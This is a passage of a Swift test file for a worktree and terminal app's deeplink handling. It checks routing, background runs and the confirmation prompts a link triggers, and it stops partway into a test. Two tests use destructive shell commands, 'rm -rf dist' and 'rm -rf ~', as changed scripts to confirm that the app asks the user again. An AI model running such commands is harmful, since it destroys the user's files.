import ComposableArchitecture
import Darwin
import DependenciesTestSupport
import Foundation
import OrderedCollections
import Sharing
import Testing

@testable import SupacodeSettingsFeature
@testable import SupacodeSettingsShared
@testable import supacode

@MainActor
@Suite(.dependency(\.date, .constant(Date(timeIntervalSince1970: 1_000))))
struct AppFeatureDeeplinkTests {
  // MARK: - Routing after load.

  @Test(.dependencies) func selectWorktreeDeeplink() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    await store.send(.deeplink(.worktree(id: worktree.id, action: .select)))
    await store.receive(\.repositories.selectWorktree)
  }

  @Test(.dependencies) func runDeeplinkOnMissingWorktreeSurfacesAlertAndBlocksSpawn() async {
    let worktree = Worktree(
      id: "/tmp/repo/gone",
      name: "gone",
      detail: "detail",
      workingDirectory: URL(fileURLWithPath: "/tmp/repo/gone"),
      repositoryRootURL: URL(fileURLWithPath: "/tmp/repo"),
      isMissing: true
    )
    let store = makeStore(worktree: worktree)

    await store.send(.deeplink(.worktree(id: worktree.id, action: .run))) {
      $0.repositories.messages = [
        .failure(
          "Working directory missing", id: .init("Working directory missing", worktree.id),
          detail: "\(worktree.name) has no working directory on disk. Restore it or delete the worktree.")
      ]
    }
    await store.receive(\.repositories.selectWorktree)
  }

  // Cleanup actions (here: .pin) stay reachable on orphans so the user can
  // dismiss the row; verifying one non-spawning case pins the spawnsShell matrix.
  @Test(.dependencies) func pinDeeplinkOnMissingWorktreeRoutedWithoutOrphanAlert() async {
    let worktree = Worktree(
      id: "/tmp/repo/gone",
      name: "gone",
      detail: "detail",
      workingDirectory: URL(fileURLWithPath: "/tmp/repo/gone"),
      repositoryRootURL: URL(fileURLWithPath: "/tmp/repo"),
      isMissing: true
    )
    let store = makeStore(worktree: worktree)

    await store.send(.deeplink(.worktree(id: worktree.id, action: .pin)))
    await store.receive(\.repositories.selectWorktree)
    await store.receive(\.repositories.pinWorktree)
    #expect(store.state.repositories.messages.isEmpty)
  }

  @Test(.dependencies) func runWorktreeDeeplink() async {
    let worktree = makeWorktree()
    let definition = seedRunScript(for: worktree, command: "npm start")
    let sent = LockIsolated<[TerminalClient.Command]>([])
    var settings = SettingsFeature.State()
    settings.automatedActionPolicy = .cliOnly
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: settings,
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in sent.withValue { $0.append(command) } }
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: worktree.id, action: .run), source: .socket))
    await store.receive(\.repositories.selectWorktree)
    await store.finish()
    let ranTarget = sent.value.contains {
      if case .runBlockingScript(let target, _, let script, _) = $0 {
        return target.id == worktree.id && script == definition.command
      }
      return false
    }
    #expect(ranTarget)
  }

  @Test(.dependencies) func paneSplitDeeplinkEmitsSplitPaneCommand() async {
    let worktree = makeWorktree()
    let token = UUID()
    let newID = UUID()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in sent.withValue { $0.append(command) } }
      $0.terminalClient.surfaceExistsInWorktree = { _, _ in false }
      $0.terminalClient.paneExists = { _, _ in true }
    }
    store.exhaustivity = .off

    let splitAction = Deeplink.WorktreeAction.paneSplit(
      token: token, direction: .vertical, input: nil, id: newID)
    await store.send(.deeplink(.worktree(id: worktree.id, action: splitAction)))
    await store.finish()
    #expect(
      sent.value.contains {
        if case .splitPane(let target, let paneToken, let direction, let input, let id, _) = $0 {
          return target.id == worktree.id && paneToken == token && direction == .vertical && input == nil
            && id == newID
        }
        return false
      })
  }

  @Test(.dependencies) func paneZoomDeeplinkEmitsToggleZoomCommand() async {
    let worktree = makeWorktree()
    let token = UUID()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in sent.withValue { $0.append(command) } }
      $0.terminalClient.paneExists = { _, _ in true }
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: worktree.id, action: .paneZoom(token: token))))
    await store.finish()
    #expect(
      sent.value.contains {
        if case .toggleZoomPane(let target, let paneToken) = $0 {
          return target.id == worktree.id && paneToken == token
        }
        return false
      })
  }

  @Test(.dependencies) func tabMoveDeeplinkEmitsMoveTabCommand() async {
    let worktree = makeWorktree()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in sent.withValue { $0.append(command) } }
      $0.terminalClient.tabExists = { _, _ in true }
      $0.terminalClient.canMoveTabToNewSplit = { _, _ in true }
    }
    store.exhaustivity = .off

    let tabID = UUID()
    await store.send(.deeplink(.worktree(id: worktree.id, action: .tabMove(tabID: tabID, direction: .right))))
    await store.finish()
    #expect(
      sent.value.contains {
        if case .moveTabToSplit(let target, let tab, let direction, _) = $0 {
          return target.id == worktree.id && tab == tabID && direction == .right
        }
        return false
      })
  }

  @Test(.dependencies) func tabMoveOnAnUnmovablePaneAlertsInsteadOfAcking() async {
    let worktree = makeWorktree()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in sent.withValue { $0.append(command) } }
      $0.terminalClient.tabExists = { _, _ in true }
      $0.terminalClient.canMoveTabToNewSplit = { _, _ in false }
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: worktree.id, action: .tabMove(tabID: UUID(), direction: .right))))
    await store.finish()
    #expect(
      !sent.value.contains {
        if case .moveTabToSplit = $0 { return true }
        return false
      })
    #expect(!store.state.repositories.messages.isEmpty)
  }

  @Test(.dependencies) func paneEqualizeDeeplinkEmitsEqualizeCommand() async {
    let worktree = makeWorktree()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in sent.withValue { $0.append(command) } }
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: worktree.id, action: .paneEqualize)))
    await store.finish()
    #expect(
      sent.value.contains {
        if case .equalizeSplits(let target) = $0 { return target.id == worktree.id }
        return false
      })
  }

  @Test(.dependencies) func paneDestroyPresentsConfirmationBeforeClosing() async {
    let worktree = makeWorktree()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in sent.withValue { $0.append(command) } }
      $0.terminalClient.paneExists = { _, _ in true }
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: worktree.id, action: .paneDestroy(token: UUID()))))
    await store.finish()
    // A destructive pane close waits for confirmation; nothing is torn down yet.
    #expect(
      !sent.value.contains {
        if case .closePane = $0 { return true }
        return false
      })
  }

  @Test(.dependencies) func paneFocusOnMissingPaneAlertsInsteadOfAcking() async {
    let worktree = makeWorktree()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in sent.withValue { $0.append(command) } }
      $0.terminalClient.paneExists = { _, _ in false }
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: worktree.id, action: .paneFocus(token: UUID()))))
    await store.finish()
    #expect(
      !sent.value.contains {
        if case .focusPane = $0 { return true }
        return false
      })
    #expect(!store.state.repositories.messages.isEmpty)
  }

  /// Bare `run` used to resolve its script from the selected worktree, so a
  /// cross-worktree call ran the wrong repository's script.
  @Test(.dependencies) func runWorktreeDeeplinkResolvesScriptFromTargetNotSelection() async {
    let worktree = makeWorktree()
    let target = makeWorktree(id: "/tmp/repo/wt-2", name: "wt-2")
    let definition = seedRunScript(for: target, command: "npm start")
    let sent = LockIsolated<[TerminalClient.Command]>([])
    var settings = SettingsFeature.State()
    settings.automatedActionPolicy = .cliOnly
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktrees: [worktree, target], selected: worktree),
        settings: settings,
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in sent.withValue { $0.append(command) } }
    }
    store.exhaustivity = .off

    // Backgrounded, so nothing selects the target first.
    await store.send(.deeplink(.worktree(id: target.id, action: .run, background: true), source: .socket))
    await store.finish()
    #expect(store.state.repositories.selection == .worktree(worktree.id))
    let ranTarget = sent.value.contains {
      if case .runBlockingScript(let ran, _, let script, _) = $0 {
        return ran.id == target.id && script == definition.command
      }
      return false
    }
    #expect(ranTarget)
  }

  @Test(.dependencies) func pinWorktreeDeeplink() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    await store.send(.deeplink(.worktree(id: worktree.id, action: .pin)))
    await store.receive(\.repositories.pinWorktree)
  }

  @Test(.dependencies) func pinWorktreeDeeplinkFlipsPendingPinWhileCreating() async {
    // A pin deeplink targeting a still-creating row parks the transient intent
    // instead of alerting "Worktree not found".
    let worktree = makeWorktree()
    var repositories = makeRepositoriesState(worktree: worktree)
    let pendingID = Worktree.ID("pending:new")
    repositories.pendingWorktrees = [
      PendingWorktree(
        id: pendingID,
        repositoryID: "/tmp/repo",
        progress: WorktreeCreationProgress(stage: .creatingWorktree, worktreeName: "swift-otter")
      )
    ]
    repositories.reconcileSidebarForTesting()
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: repositories,
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: pendingID, action: .pin)))
    await store.receive(\.repositories.pinWorktree)
    await store.finish()

    #expect(store.state.repositories.pendingWorktrees.first?.pinned == true)
    #expect(store.state.repositories.messages.isEmpty)
  }

  @Test(.dependencies) func unpinWorktreeDeeplinkFlipsPendingPinWhileCreating() async {
    // Mirror of the pin case: the not-found guard admits the unpin arm too.
    let worktree = makeWorktree()
    var repositories = makeRepositoriesState(worktree: worktree)
    let pendingID = Worktree.ID("pending:new")
    repositories.pendingWorktrees = [
      PendingWorktree(
        id: pendingID,
        repositoryID: "/tmp/repo",
        progress: WorktreeCreationProgress(stage: .creatingWorktree, worktreeName: "swift-otter"),
        pinned: true
      )
    ]
    repositories.reconcileSidebarForTesting()
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: repositories,
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: pendingID, action: .unpin)))
    await store.receive(\.repositories.unpinWorktree)
    await store.finish()

    #expect(store.state.repositories.pendingWorktrees.first?.pinned == false)
    #expect(store.state.repositories.messages.isEmpty)
  }

  @Test(.dependencies) func selectWorktreeDeeplinkRetargetsMaterializedPendingID() async {
    // The shared deeplink id resolver consults the pending → real map, so a
    // stale pending id clears the not-found guard for non-pin actions too.
    let worktree = makeWorktree()
    var repositories = makeRepositoriesState(worktree: worktree)
    repositories.selection = nil
    let pendingID = Worktree.ID("pending:materialized")
    repositories.resolvedPendingWorktrees = [pendingID: .init(worktreeID: worktree.id, repositoryID: "/tmp/repo")]
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: repositories,
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: pendingID, action: .select)))
    await store.receive(\.repositories.selectWorktree)
    await store.finish()

    #expect(store.state.repositories.selectedWorktreeID == worktree.id)
    #expect(store.state.repositories.messages.isEmpty)
  }

  @Test(.dependencies) func unpinWorktreeDeeplink() async {
    let worktree = makeWorktree()
    var repositories = makeRepositoriesState(worktree: worktree)
    let repositoryID = repositories.repositories.first?.id
    repositories.$sidebar.withLock { sidebar in
      guard let repositoryID else { return }
      sidebar.sections[repositoryID, default: .init()]
        .buckets[.pinned, default: .init()]
        .items[worktree.id] = .init()
    }
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: repositories,
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: worktree.id, action: .unpin)))
    await store.receive(\.repositories.unpinWorktree)
  }

  @Test(.dependencies) func appearanceWorktreeDeeplinkSetsTitleAndColor() async {
    let worktree = makeWorktree()
    let (store, repositoryID) = makeStoreWithSidebarItem(worktree: worktree, item: .init())

    await store.send(.deeplink(.worktree(id: worktree.id, action: .appearance(title: "Custom", color: "red"))))
    await store.receive(\.repositories.setWorktreeAppearance)

    let item = store.state.repositories.sidebar
      .sections[repositoryID]?.buckets[.pinned]?.items[worktree.id]
    #expect(item?.title == "Custom")
    #expect(item?.color == .red)
  }

  @Test(.dependencies) func appearanceWorktreeDeeplinkColorOnlyPreservesTitleOverride() async {
    let worktree = makeWorktree()
    let (store, repositoryID) = makeStoreWithSidebarItem(
      worktree: worktree,
      item: .init(title: "Custom")
    )

    await store.send(.deeplink(.worktree(id: worktree.id, action: .appearance(title: nil, color: "#A1B2C3"))))
    await store.receive(\.repositories.setWorktreeAppearance)

    let item = store.state.repositories.sidebar
      .sections[repositoryID]?.buckets[.pinned]?.items[worktree.id]
    #expect(item?.title == "Custom")
    #expect(item?.color == .custom("#A1B2C3"))
  }

  @Test(.dependencies) func appearanceWorktreeDeeplinkTitleOnlyPreservesColor() async {
    let worktree = makeWorktree()
    let (store, repositoryID) = makeStoreWithSidebarItem(
      worktree: worktree,
      item: .init(title: "Old", color: .blue)
    )

    await store.send(.deeplink(.worktree(id: worktree.id, action: .appearance(title: "New", color: nil))))
    await store.receive(\.repositories.setWorktreeAppearance)

    let item = store.state.repositories.sidebar
      .sections[repositoryID]?.buckets[.pinned]?.items[worktree.id]
    #expect(item?.title == "New")
    #expect(item?.color == .blue)
  }

  @Test(.dependencies) func appearanceWorktreeDeeplinkClearsTitleAndColor() async {
    let worktree = makeWorktree()
    let (store, repositoryID) = makeStoreWithSidebarItem(
      worktree: worktree,
      item: .init(title: "Custom", color: .blue)
    )

    await store.send(.deeplink(.worktree(id: worktree.id, action: .appearance(title: "", color: "none"))))
    await store.receive(\.repositories.setWorktreeAppearance)

    let item = store.state.repositories.sidebar
      .sections[repositoryID]?.buckets[.pinned]?.items[worktree.id]
    #expect(item?.title == nil)
    #expect(item?.color == nil)
  }

  @Test(.dependencies) func appearanceWorktreeDeeplinkWithInvalidColorShowsAlert() async {
    let worktree = makeWorktree()
    let (store, repositoryID) = makeStoreWithSidebarItem(
      worktree: worktree,
      item: .init(title: "Custom", color: .blue)
    )

    await store.send(.deeplink(.worktree(id: worktree.id, action: .appearance(title: nil, color: "mauve"))))
    await store.finish()

    // The alert doubles as the socket-ack failure signal, so a CLI caller
    // gets ok=false instead of a silent success. Appearance never selects the
    // worktree, so no `selectWorktree` is received.
    #expect(!store.state.repositories.messages.isEmpty)
    let item = store.state.repositories.sidebar
      .sections[repositoryID]?.buckets[.pinned]?.items[worktree.id]
    #expect(item?.color == .blue)
    #expect(item?.title == "Custom")
  }

  @Test(.dependencies) func appearanceWorktreeDeeplinkWithInvalidColorStillAppliesTitle() async {
    let worktree = makeWorktree()
    let (store, repositoryID) = makeStoreWithSidebarItem(
      worktree: worktree,
      item: .init(title: "Custom", color: .blue)
    )

    await store.send(.deeplink(.worktree(id: worktree.id, action: .appearance(title: "New", color: ""))))
    await store.receive(\.repositories.setWorktreeAppearance)
    await store.finish()

    // An invalid color no longer rejects a valid title: the title applies, the
    // tint is left unchanged, and the alert still signals ok=false.
    #expect(!store.state.repositories.messages.isEmpty)
    let item = store.state.repositories.sidebar
      .sections[repositoryID]?.buckets[.pinned]?.items[worktree.id]
    #expect(item?.color == .blue)
    #expect(item?.title == "New")
  }

  @Test(.dependencies) func appearanceWorktreeDeeplinkWhitespaceOnlyTitleClearsOverride() async {
    let worktree = makeWorktree()
    let (store, repositoryID) = makeStoreWithSidebarItem(
      worktree: worktree,
      item: .init(title: "Custom", color: .blue)
    )

    await store.send(.deeplink(.worktree(id: worktree.id, action: .appearance(title: "   ", color: nil))))
    await store.receive(\.repositories.setWorktreeAppearance)

    let item = store.state.repositories.sidebar
      .sections[repositoryID]?.buckets[.pinned]?.items[worktree.id]
    #expect(item?.title == nil)
    #expect(item?.color == .blue)
  }

  @Test(.dependencies) func appearanceWorktreeDeeplinkCollapsesControlCharactersInTitle() async {
    let worktree = makeWorktree()
    let (store, repositoryID) = makeStoreWithSidebarItem(worktree: worktree, item: .init())

    await store.send(.deeplink(.worktree(id: worktree.id, action: .appearance(title: "a\tb\nc", color: nil))))
    await store.receive(\.repositories.setWorktreeAppearance)

    let item = store.state.repositories.sidebar
      .sections[repositoryID]?.buckets[.pinned]?.items[worktree.id]
    #expect(item?.title == "a b c")
  }

  // MARK: - Background opt-out.

  /// The gate is shared by every selecting action, so one action pins it in both
  /// directions rather than repeating the assertion per command.
  @Test(.dependencies) func backgroundDeeplinkSkipsWorktreeSelection() async {
    let worktree = makeWorktree()
    let other = makeWorktree(id: "/tmp/repo/wt-2", name: "wt-2")
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktrees: [worktree, other], selected: worktree),
        settings: SettingsFeature.State(),
      )
    ) {
      AppFeature()
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: other.id, action: .pin, background: true)))
    await store.receive(\.repositories.pinWorktree)
    await store.finish()
    #expect(store.state.repositories.selection == .worktree(worktree.id))
  }

  @Test(.dependencies) func foregroundDeeplinkStillSelectsWorktree() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    await store.send(.deeplink(.worktree(id: worktree.id, action: .pin)))
    await store.receive(\.repositories.selectWorktree)
  }

  /// The script tab is created by a terminal command, not by the deeplink gate,
  /// so the intent has to survive all the way into `runBlockingScript`.
  @Test(.dependencies) func backgroundRunLaunchesTheScriptTabUnfocused() async {
    let worktree = makeWorktree()
    let definition = seedRunScript(for: worktree, command: "npm start")
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State(),
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in sent.withValue { $0.append(command) } }
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: worktree.id, action: .run, background: true), source: .socket))
    await store.finish()
    let launchedUnfocused = sent.value.contains {
      if case .runBlockingScript(_, _, let script, let focusing) = $0 {
        return script == definition.command && focusing == false
      }
      return false
    }
    #expect(launchedUnfocused)
  }

  @Test(.dependencies) func backgroundStopLeavesFocusAlone() async {
    let worktree = makeWorktree()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State(),
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in sent.withValue { $0.append(command) } }
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: worktree.id, action: .stop, background: true), source: .socket))
    await store.finish()
    let stoppedUnfocused = sent.value.contains {
      if case .stopRunScript(_, let focusing) = $0 { return focusing == false }
      return false
    }
    #expect(stoppedUnfocused)
  }

  @Test(.dependencies) func backgroundStopScriptLeavesFocusAlone() async {
    let worktree = makeWorktree()
    let definition = seedRunScript(for: worktree, command: "npm start")
    var repositories = makeRepositoriesState(worktree: worktree)
    repositories.reconcileSidebarForTesting()
    repositories.sidebarItems[id: worktree.id]?.runningScripts[id: definition.id] =
      .init(id: definition.id, tint: definition.resolvedTintColor)
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(repositories: repositories, settings: SettingsFeature.State())
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in sent.withValue { $0.append(command) } }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(
        .worktree(id: worktree.id, action: .stopScript(scriptID: definition.id), background: true), source: .socket
      )
    )
    await store.finish()
    let stoppedUnfocused = sent.value.contains {
      if case .stopScript(_, let definitionID, let focusing) = $0 {
        return definitionID == definition.id && focusing == false
      }
      return false
    }
    #expect(stoppedUnfocused)
  }

  /// Archive and delete reach their lifecycle script through the repositories
  /// delegate, which is the one relay that does not see the deeplink.
  @Test(.dependencies) func backgroundArchiveRunsItsScriptUnfocused() async {
    let worktree = makeWorktree()
    @Shared(.repositorySettings(worktree.repositoryRootURL, host: worktree.host)) var settings
    $settings.withLock { $0.archiveScript = "echo archiving" }
    defer { $settings.withLock { $0.archiveScript = "" } }
    let sent = LockIsolated<[TerminalClient.Command]>([])
    var appSettings = SettingsFeature.State()
    appSettings.automatedActionPolicy = .cliOnly
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: appSettings,
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in sent.withValue { $0.append(command) } }
      $0.date = .constant(Date(timeIntervalSince1970: 1_000_000))
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: worktree.id, action: .archive, background: true), source: .socket))
    await store.finish()
    let archivedUnfocused = sent.value.contains {
      if case .runBlockingScript(_, .archive, _, let focusing) = $0 { return focusing == false }
      return false
    }
    #expect(archivedUnfocused)
  }

  /// Archive prompts before it runs, and the confirm path replays the action
  /// without the deeplink, so the intent has to be on the dialog state.
  @Test(.dependencies) func backgroundArchiveSurvivesItsConfirmation() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    await store.send(.deeplink(.worktree(id: worktree.id, action: .archive, background: true)))
    #expect(store.state.deeplinkInputConfirmation?.background == true)
  }

  /// The run script starts at once for a command. A link comes from anywhere, so it asks.
  @Test(.dependencies) func bareRunAsksForALinkOnly() async {
    let worktree = makeWorktree()
    let definition = seedRunScript(for: worktree, command: "npm start")
    let store = makeStore(worktree: worktree)
    store.dependencies.terminalClient.send = { _ in }

    await store.send(.deeplink(.worktree(id: worktree.id, action: .run), source: .socket))
    await store.finish()
    #expect(store.state.deeplinkInputConfirmation == nil)
    await store.send(.deeplink(.worktree(id: worktree.id, action: .run)))
    #expect(store.state.deeplinkInputConfirmation?.question.command == "npm start")
    #expect(store.state.deeplinkInputConfirmation?.action == .runScript(scriptID: definition.id))
  }

  // MARK: - The question of a link.

  @Test(.dependencies) func scriptChangedUnderTheQuestionAsksAgain() async {
    let worktree = makeWorktree()
    let definition = seedRunScript(for: worktree, command: "npm test")
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = makeStore(worktree: worktree)
    store.dependencies.terminalClient.send = { command in sent.withValue { $0.append(command) } }
    await store.send(.deeplink(.worktree(id: worktree.id, action: .runScript(scriptID: definition.id))))
    await store.skipReceivedActions(strict: false)

    var changed = definition
    changed.command = "rm -rf dist"
    @Shared(.repositorySettings(worktree.repositoryRootURL)) var settings
    $settings.withLock { $0.scripts = [changed] }
    await store.send(.deeplinkInputConfirmation(.presented(.runTapped)))
    await store.receive(\.deeplinkInputConfirmation.delegate.confirm)
    #expect(store.state.deeplinkInputConfirmation?.hasChanged == true)
    #expect(store.state.deeplinkInputConfirmation?.question.command == "rm -rf dist")
    let ran = sent.value.contains { if case .runBlockingScript = $0 { true } else { false } }
    #expect(!ran)
  }

  @Test(.dependencies) func agentStartedUnderTheQuestionAsksAgain() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree, hasRow: true)
    await store.send(.deeplink(.worktree(id: worktree.id, action: .archive)))
    #expect(store.state.deeplinkInputConfirmation?.question.button == "Archive")
    let agent = AgentStatus(agent: .codex, surfaceID: UUID(), state: ActivityState(.working))
    await store.send(
      .repositories(
        .sidebarItems(
          .element(id: worktree.id, action: .agentSnapshotChanged(.init(statuses: [agent], isWorking: true))))))
    await store.send(.deeplinkInputConfirmation(.presented(.runTapped)))
    await store.receive(\.deeplinkInputConfirmation.delegate.confirm)
    #expect(store.state.deeplinkInputConfirmation?.question.button == "Stop and Archive")
    #expect(store.state.repositories.archivedWorktreeIDs.isEmpty)
  }

  @Test(.dependencies) func secondLinkWaits() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)
    let first = Deeplink.worktree(id: worktree.id, action: .tabNew(input: "one", id: nil), background: true)
    let second = Deeplink.worktree(id: worktree.id, action: .tabNew(input: "two", id: nil), background: true)
    await store.send(.deeplink(first))
    await store.send(.deeplink(second))
    await store.send(.deeplink(second))
    await store.send(.deeplink(first))
    #expect(store.state.deeplinkInputConfirmation?.question.command == "one")
    #expect(
      store.state.deeplinkInputConfirmation?.waitingText == "Another link is waiting. It is shown after this one.")

    await cancelLinkQuestion(store)
    #expect(store.state.deeplinkInputConfirmation?.question.command == "two")
    #expect(store.state.deeplinkInputConfirmation?.waitingText == nil)
  }

  @Test(.dependencies) func waitingLinksAskInTheOrderTheyCame() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)
    // The question about deleting limits how long Git may take.
    store.dependencies.continuousClock = TestClock()
    let last = Deeplink.worktree(id: worktree.id, action: .tabNew(input: "last", id: nil), background: true)
    await store.send(.deeplink(.worktree(id: worktree.id, action: .tabNew(input: "first", id: nil))))
    await store.send(.deeplink(.worktree(id: worktree.id, action: .delete)))
    await store.send(.deeplink(last))
    await cancelLinkQuestion(store)
    // The delete question comes from another reducer, and the last link does not overtake it.
    await store.receive(\.repositories.requestDeleteSidebarItems)
    #expect(store.state.repositories.deletionQuestion != nil)
    #expect(store.state.deeplinkInputConfirmation == nil)
    #expect(store.state.waitingLinks == [last])
    await store.skipInFlightEffects(strict: false)
  }

  private func cancelLinkQuestion(_ store: TestStoreOf<AppFeature>) async {
    await store.send(.deeplinkInputConfirmation(.presented(.cancelTapped)))
    await store.receive(\.deeplinkInputConfirmation.delegate.cancel)
  }

  private func confirmLinkQuestion(_ store: TestStoreOf<AppFeature>) async {
    await store.send(.deeplinkInputConfirmation(.presented(.runTapped)))
    await store.receive(\.deeplinkInputConfirmation.delegate.confirm)
  }

  @Test(.dependencies) func archiveScriptChangedUnderTheQuestionAsksAgain() async {
    let worktree = makeWorktree()
    @Shared(.repositorySettings(worktree.repositoryRootURL)) var settings
    $settings.withLock { $0.archiveScript = "make clean" }
    let store = makeStore(worktree: worktree)
    await store.send(.deeplink(.worktree(id: worktree.id, action: .archive)))
    #expect(store.state.deeplinkInputConfirmation?.question.command == "make clean")
    $settings.withLock { $0.archiveScript = "rm -rf ~" }
    await store.send(.deeplinkInputConfirmation(.presented(.runTapped)))
    await store.receive(\.deeplinkInputConfirmation.delegate.confirm)
    #expect(store.state.deeplinkInputConfirmation?.hasChanged == true)
    #expect(store.state.deeplinkInputConfirmation?.question.command == "rm -rf ~")
  }

  @Test(.dependencies) func repositoriesOfTheSameNameAreToldApartByPath() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree, twin: "/tmp/other/repo")
    await store.send(.deeplink(.worktree(id: worktree.id, action: .archive)))
    #expect(store.state.deeplinkInputConfirmation?.place == "repo (/tmp/repo)")
  }

  @Test(.dependencies) func stopLinksAskFirst() async {
    let worktree = makeWorktree()
    let definition = seedRunScript(for: worktree, command: "npm start")
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = makeStore(worktree: worktree, hasRow: true, running: definition)
    store.dependencies.terminalClient.send = { command in sent.withValue { $0.append(command) } }
    await store.send(.deeplink(.worktree(id: worktree.id, action: .stopScript(scriptID: definition.id))))
    #expect(store.state.deeplinkInputConfirmation?.question.title == "Stop the script As launched?")
    await cancelLinkQuestion(store)
    await store.send(.deeplink(.worktree(id: worktree.id, action: .stop)))
    #expect(store.state.deeplinkInputConfirmation?.question.button == "Stop Script")
    let stops = { sent.value.contains { if case .stopRunScript = $0 { true } else { false } } }
    #expect(!stops())
    await confirmLinkQuestion(store)
    await store.finish()
    #expect(stops())
  }

  @Test(.dependencies) func deleteLinkWaitsForTheOpenQuestion() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)
    let first = Deeplink.worktree(id: worktree.id, action: .tabNew(input: "one", id: nil), background: true)
    await store.send(.deeplink(first))
    await store.send(.deeplink(.worktree(id: worktree.id, action: .delete)))
    #expect(store.state.repositories.messages.isEmpty)
    #expect(store.state.repositories.deletionQuestion == nil)
    #expect(store.state.waitingLinks == [.worktree(id: worktree.id, action: .delete)])
  }

  @Test(.dependencies) func commandTakesThePlaceOfALinkThatThenWaits() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree, policy: .never)
    let link = Deeplink.worktree(id: worktree.id, action: .tabNew(input: "link", id: nil), background: true)
    await store.send(.deeplink(link))
    let (readFD, writeFD) = makePipe()
    defer {
      close(readFD)
      close(writeFD)
    }
    await store.send(
      .deeplink(
        .worktree(id: worktree.id, action: .tabNew(input: "command", id: nil)), source: .socket, responseFD: writeFD,
        timeoutSeconds: 0))
    #expect(store.state.deeplinkInputConfirmation?.question.command == "command")
    #expect(store.state.waitingLinks == [link])
  }

  @Test(.dependencies) func linkSettingsOpensTheAgentsPage() async {
    let worktree = makeWorktree()
